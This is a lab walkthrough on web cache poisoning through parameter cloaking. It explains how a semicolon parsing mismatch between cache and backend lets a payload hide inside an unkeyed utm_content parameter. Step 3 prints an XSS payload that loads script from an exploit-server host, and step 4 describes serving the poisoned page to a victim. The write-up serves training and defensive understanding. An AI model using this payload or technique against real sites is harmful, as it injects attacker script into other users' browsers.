## Lab: Parameter Cloaking

## Category: Web Cache Poisoning
## Difficulty: Expert
Lab link: https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws/lab-web-cache-poisoning-param-cloaking

## Overview

The cache and the backend application parse the query string differently. The cache only considers a specific parameter (e.g. utm_content) as part of the cache key, while the backend's parser treats a semicolon (;) as a parameter delimiter in addition to &. This discrepancy allows "parameter cloaking": smuggling a second, differently-interpreted value for a parameter the application actually uses (e.g. session/other sensitive parameter) past the cache's parsing logic, by hiding it inside what the cache considers to be the utm_content value.

## Vulnerability Point Identified
Endpoint: GET /?utm_content=...;<param>=<value>, where the backend parses ; as a parameter separator but the cache does not.

## Analysis
1. Confirm the backend reflects a parameter (e.g. one that controls an embedded resource URL) into the response, and that this parameter is keyed by the cache.

![alt text](screenshots/5.1.png)

2. Confirm that utm_content is unkeyed by the cache, and that the backend's parameter parser treats ; as a delimiter, so a request like:
GET /?utm_content=1;parameterX=payload HTTP/1.1

is parsed by the backend as two parameters (utm_content=1 and parameterX=payload) but seen by the cache as a single unkeyed utm_content value.

3. Use this to smuggle a malicious value into parameterX (the reflected/vulnerable parameter) while keeping the cache key based only on the (disguised, effectively arbitrary) utm_content value — bypassing any cache-busting protection keyed on parameterX.
GET /?utm_content=1;parameterX="><script src=https://exploit-server/payload.js></script> HTTP/1.1

![alt text](screenshots/5.2.png)

4. Send the crafted request until the poisoned response is cached, then confirm a plain request to the canonical URL returns the malicious payload.
Let the victim load the poisoned page so the lab detects execution of the injected script.

## Result

The lab is solved once the victim's browser executes the attacker's script delivered through the cloaked parameter. PortSwigger marks the lab as Solved.

![alt text](screenshots/5.3.png)

## Key Concepts
- Parsing discrepancies between components are a powerful cache poisoning primitive: When the cache and the origin server disagree on how to split the query string into parameters, an attacker can hide a dangerous parameter inside one the cache considers safe/ unkeyed.
- Cloaking can defeat parameter-based cache-busting defenses: Even if the vulnerable parameter itself is keyed, cloaking it inside an unkeyed parameter removes it from the cache's view entirely.
- Delimiter handling (; vs &) is a classic source of request smuggling-style discrepancies: Any difference in how two systems tokenize the same input can be abused to make each system "see" a different request.